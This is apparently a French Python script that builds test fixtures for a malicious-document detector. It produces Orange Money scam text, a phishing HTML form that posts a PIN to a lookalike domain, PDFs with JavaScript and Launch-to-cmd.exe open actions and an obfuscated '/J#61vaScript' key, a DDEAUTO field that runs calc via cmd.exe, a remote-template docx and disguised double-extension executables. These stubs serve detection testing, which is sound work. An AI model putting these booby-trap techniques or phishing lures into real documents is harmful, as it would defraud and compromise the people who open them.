"""Fabrique les documents d'essai de test/document/fixtures (domaine public).

Tous les textes sont inventés. À relancer seulement pour changer les essais :
    python3 tool/document_fixtures.py
Outils : reportlab, pikepdf, python-docx, openpyxl, python-pptx, odfpy,
LibreOffice (soffice) et qpdf.
"""

import datetime
import shutil
import subprocess
import tempfile
import zipfile
from pathlib import Path

import pikepdf
from docx import Document
from docx.oxml.ns import qn
from docx.oxml import OxmlElement
from openpyxl import Workbook
from pptx import Presentation
from pptx.util import Inches
from reportlab.lib.pagesizes import A4
from reportlab.pdfgen import canvas

OUT = Path(__file__).resolve().parents[1] / 'test/document/fixtures'
SCAM = ('Félicitations ! Vous avez gagné 500 000 FCFA. Pour recevoir votre gain, '
        'envoyez votre code secret Orange Money au 70 00 00 00 avant ce soir.')
NORMAL = 'Réunion des parents d’élèves le samedi 12 à 9 h, salle des fêtes.'
FIXED = datetime.datetime(2026, 12, 8)


def zip_deterministic(path, entries):
    with zipfile.ZipFile(path, 'w', zipfile.ZIP_DEFLATED) as z:
        for name, data in entries:
            info = zipfile.ZipInfo(name, date_time=(2026, 12, 8, 0, 0, 0))
            info.compress_type = zipfile.ZIP_DEFLATED
            z.writestr(info, data)


def rezip(src, dst, extra=(), replace=None):
    """Réécrit une archive Office avec des dates fixes, des entrées en plus
    et des parties remplacées."""
    replace = replace or {}
    with zipfile.ZipFile(src) as z:
        entries = [(n, replace.get(n, z.read(n))) for n in z.namelist()]
    zip_deterministic(dst, entries + list(extra))


def reportlab_pdf(path, lines, link=None):
    c = canvas.Canvas(str(path), pagesize=A4, invariant=1)
    y = 800
    for line in lines:
        c.drawString(60, y, line)
        y -= 18
    if link:
        c.linkURL(link, (60, y - 4, 300, y + 12), relative=0)
        c.drawString(60, y, 'Cliquez ici pour retirer votre gain')
    c.save()


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    tmp = Path(tempfile.mkdtemp())

    # PDF simple (polices standard) avec un lien caché derrière un texte.
    reportlab_pdf(OUT / 'gain.pdf', [
        'Félicitations ! Vous avez gagné 500 000 FCFA.',
        'Pour recevoir votre gain, envoyez votre code secret Orange Money',
        'au 70 00 00 00 avant ce soir.',
    ], link='http://orange-bonus-retrait.xyz/gain')

    # Texte placé dans un formulaire réutilisable (XObject), comme les
    # en-têtes de certains logiciels.
    c = canvas.Canvas(str(OUT / 'entete.pdf'), pagesize=A4, invariant=1)
    c.beginForm('entete')
    c.drawString(60, 780, 'Banque de Faso : votre compte est suspendu.')
    c.endForm()
    c.doForm('entete')
    c.drawString(60, 740, 'Réactivez-le avant 24 h.')
    c.save()

    # PDF exporté de Word par LibreOffice : polices composites, ToUnicode.
    doc = Document()
    doc.core_properties.created = FIXED
    doc.add_paragraph(NORMAL)
    doc.add_paragraph('Merci de venir nombreux. Le bureau de l’APE.')
    doc.save(tmp / 'parents.docx')
    subprocess.run(['soffice', '--headless', '--convert-to', 'pdf',
                    '--outdir', str(tmp), str(tmp / 'parents.docx')],
                   check=True, capture_output=True)
    # Objets compressés en flux d'objets, comme beaucoup de PDF récents.
    subprocess.run(['qpdf', '--object-streams=generate', '--deterministic-id',
                    str(tmp / 'parents.pdf'), str(OUT / 'parents.pdf')], check=True)

    # PDF piégé : JavaScript à l'ouverture, lancement, fichier joint.
    with pikepdf.open(OUT / 'gain.pdf') as pdf:
        js = pikepdf.Dictionary(S=pikepdf.Name.JavaScript,
                                JS=pikepdf.String('app.alert("x");'))
        pdf.Root.OpenAction = pdf.make_indirect(js)
        pdf.save(OUT / 'javascript.pdf', deterministic_id=True)
    with pikepdf.open(OUT / 'gain.pdf') as pdf:
        launch = pikepdf.Dictionary(S=pikepdf.Name.Launch,
                                    F=pikepdf.String('cmd.exe'))
        pdf.Root.OpenAction = pdf.make_indirect(launch)
        pdf.attachments['lisez-moi.exe'] = pikepdf.AttachedFileSpec(
            pdf, b'MZ\x90\x00', mime_type='application/octet-stream')
        pdf.save(OUT / 'launch.pdf', deterministic_id=True)
    # Nom de clé déguisé par des codes « #xx » (/J#61vaScript).
    raw = (OUT / 'javascript.pdf').read_bytes()
    with pikepdf.open(OUT / 'gain.pdf') as pdf:
        pdf.Root.OpenAction = pdf.make_indirect(pikepdf.Dictionary(
            S=pikepdf.Name('/JavaScript'), JS=pikepdf.String('x')))
        pdf.save(tmp / 'hidden.pdf', deterministic_id=True,
                 compress_streams=False, object_stream_mode=pikepdf.ObjectStreamMode.disable)
    hidden = (tmp / 'hidden.pdf').read_bytes().replace(b'/JavaScript', b'/J#61vaScript')
    hidden = hidden.replace(b'/JS ', b'/J#53 ')
    (OUT / 'obfuscated.pdf').write_bytes(hidden)
    del raw

    # PDF chiffré.
    subprocess.run(['qpdf', '--static-id', '--encrypt', 'lire', 'proprio', '256', '--',
                    str(OUT / 'gain.pdf'), str(OUT / 'encrypted.pdf')], check=True)

    # Word : texte, lien caché, puis variantes piégées.
    doc = Document()
    doc.core_properties.created = FIXED
    p = doc.add_paragraph(SCAM + ' ')
    part = doc.part
    r_id = part.relate_to('http://orange-bonus-retrait.xyz/gain',
                          'http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink',
                          is_external=True)
    link = OxmlElement('w:hyperlink')
    link.set(qn('r:id'), r_id)
    run = OxmlElement('w:r')
    t = OxmlElement('w:t')
    t.text = 'Retirer mon gain'
    run.append(t)
    link.append(run)
    p._p.append(link)
    doc.save(tmp / 'gain.docx')
    rezip(tmp / 'gain.docx', OUT / 'gain.docx')
    rezip(tmp / 'gain.docx', OUT / 'macros.docm',
          extra=[('word/vbaProject.bin', b'\xd0\xcf\x11\xe0VBA')])
    with zipfile.ZipFile(tmp / 'gain.docx') as z:
        settings_rels = (
            '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
            'Target="http://modeles-bureau.top/facture.dotm" TargetMode="External"/></Relationships>')
        document = z.read('word/document.xml').decode()
    rezip(tmp / 'gain.docx', OUT / 'template.docx',
          extra=[('word/_rels/settings.xml.rels', settings_rels.encode())])
    dde = document.replace(
        '<w:body>',
        '<w:body><w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>'
        'DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"</w:instrText></w:r>'
        '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>', 1)
    rezip(tmp / 'gain.docx', OUT / 'dde.docx', replace={'word/document.xml': dde.encode()})

    # Excel et PowerPoint.
    wb = Workbook()
    ws = wb.active
    ws['A1'] = 'Liste des gagnants'
    ws['A2'] = SCAM
    wb.properties.created = FIXED
    wb.save(tmp / 'gagnants.xlsx')
    rezip(tmp / 'gagnants.xlsx', OUT / 'gagnants.xlsx')
    prs = Presentation()
    slide = prs.slides.add_slide(prs.slide_layouts[5])
    slide.shapes.title.text = 'Offre spéciale'
    box = slide.shapes.add_textbox(Inches(1), Inches(2), Inches(8), Inches(2))
    box.text_frame.text = SCAM
    prs.save(tmp / 'offre.pptx')
    rezip(tmp / 'offre.pptx', OUT / 'offre.pptx')

    # OpenDocument (LibreOffice).
    subprocess.run(['soffice', '--headless', '--convert-to', 'odt',
                    '--outdir', str(tmp), str(tmp / 'parents.docx')],
                   check=True, capture_output=True)
    with zipfile.ZipFile(tmp / 'parents.odt') as z:
        entries = [(n, z.read(n)) for n in z.namelist()]
    zip_deterministic(OUT / 'parents.odt', entries)

    # RTF avec objet incorporé.
    (OUT / 'objet.rtf').write_bytes(
        b'{\\rtf1\\ansi\\deff0{\\fonttbl{\\f0 Arial;}}'
        b'\\f0 Bonjour, veuillez trouver la facture ci-jointe.\\par'
        b'{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000}}'
        b'Merci \\\'e0 vous.\\par}')

    # Page web déguisée en facture : demande un mot de passe.
    (OUT / 'facture.html').write_text(
        '<!DOCTYPE html><html><head><title>Orange Money</title></head><body>'
        '<h1>Votre facture Orange Money</h1><p>Connectez-vous pour voir votre facture.</p>'
        '<form action="https://orange-money-facture.top/connexion" method="post">'
        '<input name="numero"><input type="password" name="code">'
        '<button>Valider</button></form></body></html>', encoding='utf-8')

    # Texte simple.
    (OUT / 'message.txt').write_text(SCAM + '\n', encoding='utf-8')

    # Programmes déguisés.
    zip_deterministic(OUT / 'facture.pdf.apk', [
        ('AndroidManifest.xml', b'\x03\x00\x08\x00'), ('classes.dex', b'dex\n035\x00')])
    shutil.copy(OUT / 'facture.pdf.apk', OUT / 'recu.pdf')
    (OUT / 'photo.jpg.exe').write_bytes(b'MZ\x90\x00\x03\x00\x00\x00' + b'\x00' * 56)
    zip_deterministic(OUT / 'documents.zip', [
        ('lisez-moi.txt', b'Ouvrez le fichier ci-joint.'),
        ('facture.pdf.exe', b'MZ\x90\x00')])

    shutil.rmtree(tmp)
    for f in sorted(OUT.iterdir()):
        print(f.name, f.stat().st_size)


if __name__ == '__main__':
    main()
